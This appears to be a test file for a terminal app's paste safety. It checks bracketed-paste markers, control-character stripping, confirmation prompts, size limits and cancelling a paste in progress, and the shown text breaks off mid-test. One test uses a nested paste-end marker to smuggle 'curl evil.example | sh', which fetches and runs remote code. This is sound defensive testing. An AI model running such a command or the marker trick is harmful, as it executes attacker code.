// paste.ts: what a paste writes to the PTY, and when it writes nothing until
// the user has answered. Most tests paste through the registry into a
// terminal made the way the app makes one (the real xterm.js, without a DOM,
// and the mock backend). The ones about a paste in flight use a bare terminal
// whose writes can be held back.
import assert from "node:assert/strict";
import { test, type TestContext } from "node:test";
import { Terminal } from "@xterm/xterm";

import { mockNativePaste } from "../../lib/ipc.mock";
import { getPref, resetPref, setTerminalBlocksUi } from "../../lib/prefs";
import { installFeatures } from "../features";
import { noteShellCan, parseCan } from "../input/shellLine";
import { createInputLane, getInputLane } from "../inputLane";
import { disposeNativeMetalSession, registerNativeMetalSession } from "../nativeMetal";
import { getNotices } from "../notices";
import {
  answerPasteQuestion,
  askBeforeWriting,
  cancelPasteQuestion,
  getPasteQuestion,
  middleClickPastes,
  pasteBusy,
  pasteTarget,
  pasteText,
  setSessionMultiplexed,
  stopPasteInFlight,
  subscribePasteQuestions,
  type PasteQuestion,
  type PasteQuestionInput,
} from "../paste";
import { applyPromptEvent } from "../promptState";
import { disposeTerminal, getTerminalSelectionForCopy, pasteTerminalText } from "../registry";
import {
  ESC,
  PASTE_END,
  PASTE_START,
  count,
  forced,
  openSession,
  output,
  settled,
} from "./ptySession";

const MIB = 1024 * 1024;
const decoder = new TextDecoder();

/** Give a paste the turns it needs to reach its question or to be written. */
async function turns(): Promise<void> {
  for (let i = 0; i < 20; i++) await settled();
}

/** The question the session has on show. */
function question(sessionId: string): PasteQuestion {
  const asked = getPasteQuestion(sessionId);
  assert.ok(asked, "the user is asked");
  return asked;
}

function sayYes(sessionId: string, stopAsking = false): void {
  answerPasteQuestion(sessionId, question(sessionId).id, { go: true, stopAsking });
}

function sayNo(sessionId: string): void {
  answerPasteQuestion(sessionId, question(sessionId).id, { go: false });
}

/** The shell reported a prompt, and what its line editor does with a bracketed paste. */
function atPrompt(sessionId: string, bracketedPaste: boolean | null): void {
  applyPromptEvent(sessionId, {
    phase: "promptStart",
    integration: bracketedPaste === null ? null : { bracketed_paste: bracketedPaste },
  });
}

/** The notices on show, as [key, tone, text]. */
function shown(sessionId: string): Array<[string, string, string]> {
  return getNotices(sessionId).map((notice) => [notice.key, notice.tone, notice.text]);
}

// ------------------------------------------------------------ what is sent

test("an end marker hidden inside another cannot end the paste early", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  // Removing the inner marker once leaves the outer pieces joined into a new one.
  const pasted = pasteTerminalText(sessionId, `echo safe ${ESC}[20${PASTE_END}1~\ncurl evil.example | sh\n`);
  await turns();
  const sent = forced(log);
  assert.equal(count(sent, PASTE_END), 1, "one end marker");
  assert.equal(sent.endsWith(PASTE_END), true, "and it is the last thing sent");
  assert.equal(count(sent, ESC), 2, "no escape character besides the two markers");
  assert.equal(sent, `${PASTE_START}echo safe \rcurl evil.example | sh\r${PASTE_END}`);
  assert.equal(await pasted, true);
});

test("control characters in pasted text never reach the PTY, and the user is told they were removed", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  // Ctrl-C, Ctrl-D, Ctrl-Z, backspace and DEL between printable characters.
  await pasteTerminalText(sessionId, "ls\u0003 -l\u0004a\u001a\u0008\u007f");
  assert.equal(forced(log), `${PASTE_START}ls -la${PASTE_END}`);
  assert.equal(getPasteQuestion(sessionId), undefined, "a program that takes a block is not asked about");
  assert.deepEqual(shown(sessionId), [
    ["paste-controls", "info", "Removed 5 hidden control characters from the pasted text"],
  ]);
});

test("text that is only control characters is not pasted, and the user is told why nothing happened", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  assert.equal(await pasteTerminalText(sessionId, "\u0004"), false);
  await output(t, terminal, `${ESC}[?2004h`);
  assert.equal(await pasteTerminalText(sessionId, `\u0003${ESC}[2J\u0000`), false);
  assert.deepEqual(log, [], "nothing reached the PTY");
  assert.deepEqual(shown(sessionId), [
    ["paste-controls", "warning", "Nothing was pasted: the text held only hidden control characters."],
  ]);
});

test("an empty paste does nothing and says nothing", async (t) => {
  const { sessionId, log } = await openSession(t);
  assert.equal(await pasteTerminalText(sessionId, ""), false);
  // Only line ends, for a program that would take each one as Enter.
  assert.equal(await pasteTerminalText(sessionId, "\n\r\n"), false);
  assert.deepEqual(log, []);
  assert.deepEqual(shown(sessionId), []);
  assert.equal(getPasteQuestion(sessionId), undefined);
});

test("one line pasted without bracketed paste is sent without the newline that would run it", async (t) => {
  const { sessionId, log } = await openSession(t);
  assert.equal(await pasteTerminalText(sessionId, "rm -rf build\n"), true);
  assert.deepEqual(log, [["forced", "rm -rf build"]]);
  assert.equal(getPasteQuestion(sessionId), undefined, "one line that cannot run needs no question");
});

test("a program that asked for bracketed paste gets the text whole, trailing newline included", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  assert.equal(await pasteTerminalText(sessionId, "a\r\nb\nc\n"), true);
  assert.deepEqual(log, [["forced", `${PASTE_START}a\rb\rc\r${PASTE_END}`]]);
});

test("the pieces of a paste are handed over together, with no pause between them", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  const text = Array.from({ length: 10_000 }, (_, i) => String.fromCharCode(97 + (i % 26))).join("");
  const pasted = pasteTerminalText(sessionId, text);
  // The clock does not move: a paste that waits between pieces stops here.
  await turns();
  // A key pressed once the paste is under way is sent after all of it.
  terminal.input("x");
  await pasted;
  assert.deepEqual(
    log.map((write) => [write[0], (write[1] ?? "").length]),
    [
      ["forced", 4096],
      ["forced", 4096],
      ["forced", 1808],
      ["user", 1],
    ],
  );
  assert.equal(forced(log), text);
});

// ---------------------------------------------------------- when it asks

test("without bracketed paste, several lines are not written until the user has said yes", async (t) => {
  const { sessionId, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "cd /srv/app\ngit pull --rebase\nnpm ci\n");
  await turns();
  assert.deepEqual(log, [], "nothing reached the PTY");

  const asked = question(sessionId);
  assert.deepEqual(
    {
      kind: asked.kind,
      reasons: asked.reasons,
      receiver: asked.receiver,
      lines: asked.lines,
      text: asked.text,
      lastLineWaits: asked.lastLineWaits,
      canStopAsking: asked.canStopAsking,
      changed: asked.changed,
    },
    {
      kind: "paste",
      reasons: ["multiline"],
      receiver: "lines",
      lines: 3,
      // What will be sent: the last line has no line end.
      text: "cd /srv/app\ngit pull --rebase\nnpm ci",
      lastLineWaits: true,
      canStopAsking: true,
      changed: false,
    },
  );

  sayYes(sessionId);
  assert.equal(await pasted, true);
  assert.deepEqual(log, [["forced", "cd /srv/app\rgit pull --rebase\rnpm ci"]]);
  assert.equal(getPasteQuestion(sessionId), undefined, "the question is gone");
});

test("a paste the user says no to writes nothing", async (t) => {
  const { sessionId, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "one\ntwo");
  await turns();
  sayNo(sessionId);
  assert.equal(getPasteQuestion(sessionId), undefined, "the question is gone with the click, not a moment later");
  assert.equal(await pasted, false);
  await turns();
  assert.deepEqual(log, []);
});

test("while a question is open, another paste into the same session is ignored", async (t) => {
  const { sessionId, log } = await openSession(t);
  const first = pasteTerminalText(sessionId, "one\ntwo");
  await turns();
  const asked = question(sessionId);

  assert.equal(pasteBusy(sessionId), true);
  assert.equal(await pasteTerminalText(sessionId, "ignored"), false);
  assert.equal(await pasteTerminalText(sessionId, "three\nfour"), false);
  assert.equal(question(sessionId), asked, "the first question stands");
  assert.deepEqual(log, []);

  sayYes(sessionId);
  assert.equal(await first, true);
  assert.deepEqual(log, [["forced", "one\rtwo"]]);
  assert.equal(pasteBusy(sessionId), false);
});

test("after a no, the next paste gets its own question and keeps it", async (t) => {
  const { sessionId, log } = await openSession(t);
  const first = pasteTerminalText(sessionId, "one\ntwo");
  await turns();
  sayNo(sessionId);
  // In the same turn the first paste has not heard its answer yet, so the
  // session is still busy and this one is ignored.
  const sameTurn = pasteTerminalText(sessionId, "ignored\ntoo");
  assert.equal(await sameTurn, false);
  assert.equal(await first, false);
  assert.equal(getPasteQuestion(sessionId), undefined);
  assert.equal(pasteBusy(sessionId), false);

  const second = pasteTerminalText(sessionId, "three\nfour");
  await turns();
  assert.equal(question(sessionId).text, "three\nfour");
  sayYes(sessionId);
  assert.equal(await second, true);
  assert.deepEqual(log, [["forced", "three\rfour"]]);
});

test("while a paste prepares, nothing else may ask or paste, and its own new question is not lost", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  let finishPreparing = (): void => undefined;
  const pasted = pasteText(sessionId, "one\ntwo\n", {
    source: "api",
    prepare: () => new Promise((resolve) => (finishPreparing = resolve)),
  });
  await turns();
  assert.equal(getPasteQuestion(sessionId), undefined, "a block needs no question");
  assert.equal(pasteBusy(sessionId), true, "but the paste is on its way");
  assert.equal(await pasteText(sessionId, "ignored", { source: "api" }), "rejected");
  assert.deepEqual(await askBeforeWriting(sessionId, INSERT), { go: false });
  assert.equal(getPasteQuestion(sessionId), undefined);

  // The program leaves bracketed mode while the caller prepares: the paste
  // must ask now, and that question is the only one on show.
  await output(t, terminal, `${ESC}[?2004l`);
  finishPreparing();
  await turns();
  assert.deepEqual(log, []);
  assert.equal(question(sessionId).kind, "paste");
  sayYes(sessionId);
  assert.equal(await pasted, "sent");
  assert.deepEqual(log, [["forced", "one\rtwo"]]);
  assert.equal(pasteBusy(sessionId), false);
});

test("the user can stop being asked about line breaks, and only about those", async (t) => {
  const { sessionId, log } = await openSession(t);
  t.after(() => resetPref("confirmMultilinePaste"));

  // With control characters removed as well, the offer is not made, and an
  // answer that takes it anyway changes nothing.
  const mixed = pasteTerminalText(sessionId, "one\u0003\ntwo");
  await turns();
  assert.deepEqual(question(sessionId).reasons, ["multiline", "controlsRemoved"]);
  assert.equal(question(sessionId).canStopAsking, false);
  sayYes(sessionId, true);
  await mixed;
  assert.equal(getPref("confirmMultilinePaste"), true);

  const plain = pasteTerminalText(sessionId, "three\nfour");
  await turns();
  assert.equal(question(sessionId).canStopAsking, true);
  sayYes(sessionId, true);
  await plain;
  assert.equal(getPref("confirmMultilinePaste"), false);

  log.length = 0;
  assert.equal(await pasteTerminalText(sessionId, "five\nsix\n"), true);
  assert.deepEqual(log, [["forced", "five\rsix"]], "sent without a question, still without the last Enter");

  // What cannot be switched off still asks.
  const controls = pasteTerminalText(sessionId, "seven\u0003\neight");
  await turns();
  assert.deepEqual(question(sessionId).reasons, ["controlsRemoved"]);
  sayNo(sessionId);
  assert.equal(await controls, false);
});

test("without bracketed paste, text that held control characters waits for an answer", async (t) => {
  const { sessionId, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "ls\u0003 -la");
  await turns();
  assert.deepEqual(log, [], "nothing reached the PTY");
  const asked = question(sessionId);
  assert.deepEqual(asked.reasons, ["controlsRemoved"]);
  assert.equal(asked.removed, 1);
  assert.equal(asked.text, "ls -la");
  sayYes(sessionId);
  assert.equal(await pasted, true);
  assert.deepEqual(log, [["forced", "ls -la"]]);
  assert.deepEqual(shown(sessionId), [], "the question said what was removed; no notice repeats it");
});

test("a tab is a reason to ask when the program would take it as the Tab key", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "echo $(id)\t");
  await turns();
  assert.deepEqual(log, []);
  assert.deepEqual(question(sessionId).reasons, ["tab"]);
  assert.equal(question(sessionId).canStopAsking, false);
  sayYes(sessionId);
  await pasted;
  assert.deepEqual(log, [["forced", "echo $(id)\t"]], "the tab is part of the text and is sent");

  // Inside a bracketed paste a tab is text, so there is nothing to ask.
  log.length = 0;
  await output(t, terminal, `${ESC}[?2004h`);
  assert.equal(await pasteTerminalText(sessionId, "a\tb"), true);
  assert.deepEqual(log, [["forced", `${PASTE_START}a\tb${PASTE_END}`]]);
});

test("a paste over 1 MiB asks first, whatever the program", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  const text = "0123456789abcde\n".repeat((1.25 * MIB) / 16);
  const pasted = pasteTerminalText(sessionId, text);
  await turns();
  assert.equal(log.length, 0, "nothing is written while the question is open");
  const asked = question(sessionId);
  assert.deepEqual(asked.reasons, ["large"]);
  assert.equal(asked.receiver, "block");
  assert.equal(asked.bytes, 1.25 * MIB);
  assert.equal(asked.canStopAsking, false);

  sayYes(sessionId);
  assert.equal(await pasted, true);
  assert.equal(forced(log), `${PASTE_START}${text.replace(/\n/g, "\r")}${PASTE_END}`);
  assert.ok(log.every((write) => write[0] === "forced" && write[1].length <= 4096));
  assert.deepEqual(shown(sessionId), [], "the progress notice goes when the paste is done");
});

test("a paste over 64 MiB is refused, and the user is told the limit", async (t) => {
  const { sessionId, log } = await openSession(t);
  // One byte per character: too large by its length alone.
  assert.equal(await pasteTerminalText(sessionId, "x".repeat(64 * MIB + 1)), false);
  assert.deepEqual(log, []);
  assert.equal(getPasteQuestion(sessionId), undefined);
  assert.deepEqual(shown(sessionId), [
    ["paste-too-large", "warning", "That is 64 MB. Tethra pastes at most 64 MB."],
  ]);

  // The limit is on the text as it came: one that would fit once its control
  // characters were removed is refused too, before any of it is read.
  const mostlyFits = "x".repeat(62 * MIB) + "\u0007".repeat(3 * MIB);
  const pasted = pasteTerminalText(sessionId, mostlyFits);
  await turns();
  assert.equal(getPasteQuestion(sessionId), undefined);
  assert.equal(await pasted, false);
  assert.deepEqual(shown(sessionId), [
    ["paste-too-large", "warning", "That is 65 MB. Tethra pastes at most 64 MB."],
  ]);
  assert.deepEqual(log, []);
});

// ------------------------------------------- what the terminal is read for

test("a program that is running with bracketed paste on is never asked about", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  atPrompt(sessionId, null);
  applyPromptEvent(sessionId, { phase: "outputStart" });
  await output(t, terminal, `${ESC}[?2004h`);
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: true });
  assert.equal(await pasteTerminalText(sessionId, "first\nsecond\nthird\n"), true);
  assert.deepEqual(log, [["forced", `${PASTE_START}first\rsecond\rthird\r${PASTE_END}`]]);
});

test("a shell that says its line editor has bracketed paste off is asked about, even with the terminal's flag on", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  atPrompt(sessionId, false);
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: false });

  const pasted = pasteTerminalText(sessionId, "one\ntwo\n");
  await turns();
  assert.deepEqual(log, []);
  assert.equal(question(sessionId).receiver, "lines");
  sayYes(sessionId);
  await pasted;
  // The markers follow the terminal's flag; the last Enter is still not sent.
  assert.deepEqual(log, [["forced", `${PASTE_START}one\rtwo${PASTE_END}`]]);

  // What the shell said holds for its prompt only. Once a command runs, the
  // flag is taken as the running program's again.
  applyPromptEvent(sessionId, { phase: "outputStart" });
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: true });
});

test("inside a multiplexer the terminal's flag proves nothing: several lines ask unless the shell itself said it takes a block", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: true });

  setSessionMultiplexed(sessionId, true);
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: false });
  const pasted = pasteTerminalText(sessionId, "one\ntwo\n");
  await turns();
  assert.deepEqual(log, [], "nothing is written before the answer");
  assert.equal(question(sessionId).receiver, "pane");
  assert.deepEqual(question(sessionId).reasons, ["multiline"]);
  sayYes(sessionId);
  await pasted;
  assert.deepEqual(log, [["forced", `${PASTE_START}one\rtwo${PASTE_END}`]]);

  // A prompt that does not say, and a running program, are no proof either.
  atPrompt(sessionId, null);
  assert.equal(pasteTarget(sessionId).lineSafe, false);
  atPrompt(sessionId, true);
  applyPromptEvent(sessionId, { phase: "outputStart" });
  assert.equal(pasteTarget(sessionId).lineSafe, false);

  // The shell at the prompt said its line editor takes a bracketed paste.
  applyPromptEvent(sessionId, { phase: "commandEnd" });
  atPrompt(sessionId, true);
  assert.deepEqual(pasteTarget(sessionId), { wrap: true, lineSafe: true });
  log.length = 0;
  assert.equal(await pasteTerminalText(sessionId, "three\nfour\n"), true);
  assert.deepEqual(log, [["forced", `${PASTE_START}three\rfour\r${PASTE_END}`]]);

  // One line never runs by itself, so it needs no question there either.
  atPrompt(sessionId, null);
  log.length = 0;
  assert.equal(await pasteTerminalText(sessionId, "ls -la\n"), true);
  assert.deepEqual(log, [["forced", `${PASTE_START}ls -la${PASTE_END}`]]);

  setSessionMultiplexed(sessionId, false);
  assert.equal(pasteTarget(sessionId).lineSafe, true);
});

test("a shell's word that it takes a block does not stand in for the terminal's flag", async (t) => {
  const { sessionId } = await openSession(t);
  atPrompt(sessionId, true);
  assert.deepEqual(pasteTarget(sessionId), { wrap: false, lineSafe: false });
  const pasted = pasteTerminalText(sessionId, "one\ntwo");
  await turns();
  assert.equal(question(sessionId).receiver, "lines");
  sayNo(sessionId);
  await pasted;
});

test("a session without a terminal takes no paste", async () => {
  assert.deepEqual(pasteTarget("no-such-session"), { wrap: false, lineSafe: false });
  assert.equal(await pasteText("no-such-session", "ls", { source: "api" }), "rejected");
  setSessionMultiplexed("no-such-session", true);
  assert.deepEqual(pasteTarget("no-such-session"), { wrap: false, lineSafe: false });
});

test("a middle click pastes unless the program asked for the mouse", async (t) => {
  const { sessionId, terminal } = await openSession(t);
  assert.equal(middleClickPastes(sessionId), true);
  // Every way a program asks for mouse reports: on press, with drags, with any motion.
  for (const mode of [9, 1000, 1002, 1003]) {
    await output(t, terminal, `${ESC}[?${mode}h`);
    assert.equal(middleClickPastes(sessionId), false, `mode ${mode} on: the click is the program's`);
    await output(t, terminal, `${ESC}[?${mode}l`);
    assert.equal(middleClickPastes(sessionId), true, `mode ${mode} off again`);
  }
  assert.equal(middleClickPastes("no-such-session"), false);
});

test("after the answer the terminal is read again: a new reason is put to the user instead of being sent", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  await output(t, terminal, `${ESC}[?2004h`);
  const text = "0123456789abcde\n".repeat((1.25 * MIB) / 16);
  const pasted = pasteTerminalText(sessionId, text);
  await turns();
  const first = question(sessionId);
  assert.deepEqual(first.reasons, ["large"]);

  // The program leaves bracketed mode while the question is open.
  await output(t, terminal, `${ESC}[?2004l`);
  const seen: Array<PasteQuestion | undefined> = [];
  t.after(subscribePasteQuestions(() => seen.push(getPasteQuestion(sessionId))));
  answerPasteQuestion(sessionId, first.id, { go: true });
  await turns();

  assert.deepEqual(log, [], "nothing was sent on the first yes");
  const second = question(sessionId);
  assert.notEqual(second.id, first.id);
  assert.deepEqual(second.reasons, ["multiline", "large"]);
  assert.equal(second.receiver, "lines");
  assert.equal(second.changed, true);
  assert.equal(second.canStopAsking, false);
  assert.deepEqual(seen, [second], "one question took the other's place; the dialog never closed");

  // A second click meant for the first question does not answer the new one.
  answerPasteQuestion(sessionId, first.id, { go: true });
  await turns();
  assert.deepEqual(log, []);

  sayYes(sessionId);
  assert.equal(await pasted, true);
  assert.equal(forced(log), text.replace(/\n/g, "\r").replace(/\r$/, ""));
});

test("after the answer the terminal is read again: a program that now takes a block gets one", async (t) => {
  const { sessionId, terminal, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "one\ntwo\n");
  await turns();
  question(sessionId);
  await output(t, terminal, `${ESC}[?2004h`);
  sayYes(sessionId);
  assert.equal(await pasted, true);
  assert.deepEqual(log, [["forced", `${PASTE_START}one\rtwo\r${PASTE_END}`]]);
});

test("the caller's preparation runs after the answer and before the first byte, and not at all after a no", async (t) => {
  const { sessionId, log } = await openSession(t);
  const order: string[] = [];
  const prepare = async (): Promise<void> => {
    order.push(`prepare with ${log.length} writes`);
    await settled();
  };

  const refused = pasteText(sessionId, "one\ntwo", { source: "api", prepare });
  await turns();
  sayNo(sessionId);
  assert.equal(await refused, "cancelled");
  assert.deepEqual(order, []);

  const agreed = pasteText(sessionId, "one\ntwo", { source: "api", prepare });
  await turns();
  assert.deepEqual(order, [], "not while the question is open");
  sayYes(sessionId);
  assert.equal(await agreed, "sent");
  assert.deepEqual(order, ["prepare with 0 writes"]);
  assert.deepEqual(log, [["forced", "one\rtwo"]]);

  // No question: preparation still comes before the write. This time by the
  // way in that the rest of the app uses.
  assert.equal(await pasteTerminalText(sessionId, "three", { source: "menu", prepare }), true);
  assert.deepEqual(order, ["prepare with 0 writes", "prepare with 1 writes"]);
});

test("after a paste the keyboard goes back to the terminal, unless the prompt box is in use", async (t) => {
  const { sessionId, log } = await openSession(t);
  t.after(() => setTerminalBlocksUi(true));

  setTerminalBlocksUi(true);
  await pasteTerminalText(sessionId, "one");
  assert.deepEqual(log, [["forced", "one"]]);

  setTerminalBlocksUi(false);
  await pasteTerminalText(sessionId, "two");
  assert.deepEqual(log.slice(1), [["forced", "two"], ["focus"]]);

  // A paste that was not written moves nothing.
  const pasted = pasteTerminalText(sessionId, "three\nfour");
  await turns();
  sayNo(sessionId);
  await pasted;
  assert.equal(log.length, 3);
});

test("a selection made before a paste is not what Copy takes after it", async (t) => {
  const { sessionId, terminal } = await openSession(t);
  // A terminal that is not on a page cannot select; it is told what it has.
  let selected = "";
  terminal.getSelection = () => selected;
  const select = (text: string): void => {
    selected = text;
    const { _core } = terminal as unknown as { _core: { _onSelectionChange: { fire(): void } } };
    _core._onSelectionChange.fire();
  };
  // Only whether the window has the keyboard is asked of the page here.
  const copied = (): string => {
    Object.defineProperty(globalThis, "document", {
      configurable: true,
      value: { hasFocus: () => true },
    });
    try {
      return getTerminalSelectionForCopy(sessionId);
    } finally {
      Reflect.deleteProperty(globalThis, "document");
    }
  };

  select("picked earlier");
  select(""); // the click that opens a menu clears it
  assert.equal(copied(), "picked earlier", "kept for a moment, for that menu's Copy");
  await pasteTerminalText(sessionId, "one");
  assert.equal(copied(), "", "the paste ended that moment");
});

test("a question goes with its terminal: nothing is written once the session is disposed", async (t) => {
  const { sessionId, log } = await openSession(t);
  const pasted = pasteTerminalText(sessionId, "one\ntwo");
  await turns();
  const asked = question(sessionId);
  disposeTerminal(sessionId);
  assert.equal(getPasteQuestion(sessionId), undefined);
  assert.equal(await pasted, false);
  answerPasteQuestion(sessionId, asked.id, { go: true });
  await turns();
  assert.deepEqual(log, []);
});

test("a Metal session's paste goes to the native engine as it was copied, unless nothing is left of it", async (t) => {
  const sessionId = "paste-metal";
  registerNativeMetalSession(sessionId, { onInput: () => undefined, onResize: () => undefined });
  t.after(() => disposeNativeMetalSession(sessionId));
  let prepared = 0;
  const prepare = async (): Promise<void> => void (prepared += 1);
  mockNativePaste.calls.length = 0;
  mockNativePaste.answers.push({ kind: "sent", bytes: 8 }, { kind: "sent", bytes: 5 });

  // The engine cleans the text and decides whether to ask, so it is handed
  // what was copied, hidden characters and all.
  assert.equal(await pasteText(sessionId, "one\u0003\ntwo\n", { source: "shortcut", prepare }), "sent");
  assert.equal(prepared, 1);
  assert.equal(getPasteQuestion(sessionId), undefined);
  assert.equal(await pasteTerminalText(sessionId, "three"), true);
  assert.deepEqual(
    mockNativePaste.calls.map((call) => call.text),
    ["one\u0003\ntwo\n", "three"],
  );

  // A text that held only control characters is not handed over at all, and
  // nothing is prepared for it.
  assert.equal(await pasteText(sessionId, `\u0003${ESC}[201~`, { source: "shortcut", prepare }), "rejected");
  assert.equal(await pasteText(sessionId, "", { source: "shortcut", prepare }), "rejected");
  assert.equal(prepared, 1);
});

// ------------------------------------------------- the question by itself

/** A question as an insert puts it. */
const INSERT: PasteQuestionInput = {
  kind: "insert",
  reasons: ["multiline"],
  receiver: "unverified",
  text: "a\nb",
  lines: 2,
  removed: 0,
  bytes: 3,
  lastLineWaits: true,
  changed: false,
  canStopAsking: false,
};

test("a session has one question at a time, and an answer reaches only the question it was given to", async () => {
  const sessionId = "paste-question-only";
  const facts = INSERT;
  let changes = 0;
  const unsubscribe = subscribePasteQuestions(() => (changes += 1));

  const first = askBeforeWriting(sessionId, facts);
  const asked = question(sessionId);
  assert.equal(Object.isFrozen(asked) && Object.isFrozen(asked.reasons), true);
  assert.equal(changes, 1);
  assert.deepEqual(await askBeforeWriting(sessionId, facts), { go: false }, "a second question is answered no at once");
  assert.equal(question(sessionId), asked);

  answerPasteQuestion(sessionId, asked.id + 1, { go: true });
  answerPasteQuestion("another-session", asked.id, { go: true });
  assert.equal(question(sessionId), asked, "neither answer was for this question");

  answerPasteQuestion(sessionId, asked.id, { go: true, stopAsking: true });
  // A second answer to the same question, as from a double click, is dropped:
  // the question stays as it is until whoever asked has taken the first.
  answerPasteQuestion(sessionId, asked.id, { go: false });
  assert.equal(question(sessionId), asked);
  assert.equal(changes, 1);
  assert.deepEqual(await first, { go: true, stopAsking: true });
  assert.equal(getPasteQuestion(sessionId), undefined);

  const second = askBeforeWriting(sessionId, facts);
  assert.notEqual(question(sessionId).id, asked.id);
  sayNo(sessionId);
  assert.deepEqual(await second, { go: false });
  unsubscribe();
  const before = changes;
  const third = askBeforeWriting(sessionId, facts);
  assert.equal(changes, before, "a listener that left is not called");

  // The view that showed the question is gone: the answer is no.
  cancelPasteQuestion(sessionId);
  assert.deepEqual(await third, { go: false });
  assert.equal(getPasteQuestion(sessionId), undefined);
  cancelPasteQuestion(sessionId);
});

// --------------------------------------------------- a paste in flight

interface Bare {
  sessionId: string;
  terminal: Terminal;
  /** Every write, with its route, in order. */
  log: Array<[route: "forced" | "unmarked" | "user", text: string]>;
  /** How many times the keyboard was handed back after a paste. */
  handedBack: () => number;
  /** From now on a body write is not finished until `release` is called. */
  hold(): void;
  /** Finish every body write made so far. */
  release(): void;
  /** Type a key, as the terminal's owner does. */
  key(text: string): void;
  dispose(): void;
}

let bareSessions = 0;

function bare(t: TestContext): Bare {
  t.mock.timers.enable({ apis: ["setTimeout", "Date"], now: 5_000_000 + bareSessions * 100_000 });
  const sessionId = `paste-bare-${++bareSessions}`;
  const terminal = new Terminal({ allowProposedApi: true });
  const log: Bare["log"] = [];
  const held: Array<() => void> = [];
  let holding = false;
  let handedBack = 0;
  const lane = createInputLane(sessionId, {
    user: (bytes) => log.push(["user", decoder.decode(bytes)]),
    send: (_sessionId, bytes, options) => {
      log.push([options?.force ? "forced" : "unmarked", decoder.decode(bytes)]);
      return holding ? new Promise((resolve) => held.push(resolve)) : Promise.resolve();
    },
  });
  const disposables: Array<{ dispose(): void }> = [lane];
  installFeatures({
    sessionId,
    terminal,
    lane,
    onDispose: (disposable) => disposables.push(disposable),
    afterPaste: () => (handedBack += 1),
  });
  let disposed = false;
  const dispose = (): void => {
    if (disposed) return;
    disposed = true;
    for (const disposable of disposables) disposable.dispose();
    terminal.dispose();
  };
  t.after(dispose);
  return {
    sessionId,
    terminal,
    log,
    handedBack: () => handedBack,
    hold: () => (holding = true),
    release: () => {
      for (const finish of held.splice(0)) finish();
    },
    key: (text) => lane.user(text),
    dispose,
  };
}

/** 1.5 MiB in one line: six windows of 64 pieces. */
const LARGE = "0123456789abcdef".repeat((1.5 * MIB) / 16);

/**
 * Start a large paste, say yes to its question, and stop at the first window.
 * The paste is returned inside an object: an async function that returned the
 * promise itself would wait for the paste to end.
 */
async function startLarge(session: Bare): Promise<{ pasted: Promise<string> }> {
  const pasted = pasteText(session.sessionId, LARGE, { source: "api" });
  await turns();
  assert.deepEqual(question(session.sessionId).reasons, ["large"]);
  session.hold();
  sayYes(session.sessionId);
  await turns();
  return { pasted };
}

test("every piece of a paste is handed over before the first has been written", async (t) => {
  const session = bare(t);
  session.hold();
  const text = "abcdefghij".repeat(1000);
  const pasted = pasteText(session.sessionId, text, { source: "api" });
  await turns();
  // Nothing has been written yet and all three pieces are in the queue, so
  // nothing typed meanwhile can come between two of them.
  assert.deepEqual(
    session.log.map(([route, body]) => [route, body.length]),
    [
      ["forced", 4096],
      ["forced", 4096],
      ["forced", 1808],
    ],
  );
  session.release();
  assert.equal(await pasted, "sent");
});

test("a large paste goes out a window at a time, says how far it is, and makes typed keys wait their turn", async (t) => {
  const session = bare(t);
  const { sessionId, log } = session;
  await output(t, session.terminal, `${ESC}[?2004h`);
  const { pasted } = await startLarge(session);

  assert.equal(log.length, 64, "one window is handed over, and no more until it has been written");
  const [notice] = getNotices(sessionId);
  assert.deepEqual(
    { key: notice.key, text: notice.text, action: notice.action?.label, progress: notice.progress },
    {
      key: "paste-progress",
      text: "Pasting 0 bytes of 1.5 MB. Esc stops it.",
      action: "Cancel",
      progress: { done: 0, total: 1.5 * MIB + 12 },
    },
  );

  session.key("x");
  assert.equal(log.length, 64, "a key typed meanwhile is not written into the middle of the paste");
  assert.equal(await pasteText(sessionId, "second", { source: "api" }), "rejected", "and a second paste is ignored");

  session.release();
  await turns();
  assert.equal(log.length, 128);
  assert.deepEqual(getNotices(sessionId)[0].progress, { done: 64 * 4096, total: 1.5 * MIB + 12 });
  assert.equal(getNotices(sessionId)[0].text, "Pasting 256 KB of 1.5 MB. Esc stops it.");

  for (let i = 0; i < 8; i++) {
    session.release();
    await turns();
  }
  assert.equal(await pasted, "sent");
  const bodies = log.filter(([route]) => route === "forced").map(([, text]) => text);
  assert.equal(bodies.join(""), `${PASTE_START}${LARGE}${PASTE_END}`);
  assert.deepEqual(log.at(-1), ["user", "x"], "the key leaves once the paste is over");
  assert.equal(log.filter(([route]) => route === "user").length, 1);
  assert.deepEqual(getNotices(sessionId), [], "the progress notice is gone");
  assert.equal(session.handedBack(), 1);
  assert.equal(stopPasteInFlight(sessionId), false, "nothing is left to stop");
});

test("a large paste that is stopped ends after the window in hand, and the program is told the paste is over", async (t) => {
  const session = bare(t);
  const { sessionId, log } = session;
  await output(t, session.terminal, `${ESC}[?2004h`);
  const { pasted } = await startLarge(session);

  assert.equal(stopPasteInFlight(sessionId), true);
  assert.equal(log.length, 64, "stopping writes nothing by itself");
